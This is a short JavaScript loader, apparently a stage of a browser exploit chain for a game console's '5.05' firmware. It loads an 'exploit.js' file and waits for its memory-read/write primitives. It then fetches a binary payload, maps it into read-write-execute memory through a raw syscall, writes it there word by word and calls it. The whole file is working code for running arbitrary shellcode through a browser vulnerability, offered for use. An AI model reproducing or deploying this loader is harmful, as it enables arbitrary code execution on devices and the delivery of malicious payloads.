/* 5.05 — shellcode يُكتب ثم fcall */
(function (w) {
  function loadSeq(list, done) {
    var i = 0;
    function next() {
      if (i >= list.length) { done(); return; }
      var s = document.createElement("script");
      s.src = list[i++];
      s.onload = next;
      s.onerror = function () { done(); };
      document.head.appendChild(s);
    }
    next();
  }
  function waitFor(names, done) {
    var t = 0, n = setInterval(function () {
      var ok = true;
      for (var i = 0; i < names.length; i++) {
        if (typeof w[names[i]] === "undefined") { ok = false; }
      }
      if (ok) { clearInterval(n); done(); return; }
      if (++t > 100) { clearInterval(n); }
    }, 300);
  }
  w.MK_INIT = function (done) {
    loadSeq(["exploit.js"], function () { waitFor(["p", "int64"], done); });
  };
  w.MK_SEND = function (file, label, done) {
    if (!w.p || !w.int64) { done(false); return; }
    var req = new XMLHttpRequest();
    req.responseType = "arraybuffer";
    req.open("GET", file);
    req.onreadystatechange = function () {
      if (req.readyState !== 4) { return; }
      if (req.status && req.status !== 200) { done(false); return; }
      try {
        var pad = 4 - (req.response.byteLength % 4) % 4;
        var tmp = new Uint8Array(req.response.byteLength + pad);
        tmp.set(new Uint8Array(req.response), 0);
        var sc = new Uint32Array(tmp.buffer);
        var addr = new w.int64(0x26100000, 0x00000009);
        w.p.syscall(477, addr, 0x300000, 7, 0x41000, -1, 0);
        for (var i = 0; i < sc.length; i++) { w.p.write4(addr.add32(0x100000 + i * 4), sc[i]); }
        w.p.fcall(addr);
        done(true);
      } catch (e) { done(false); }
    };
    req.send();
  };
})(window);
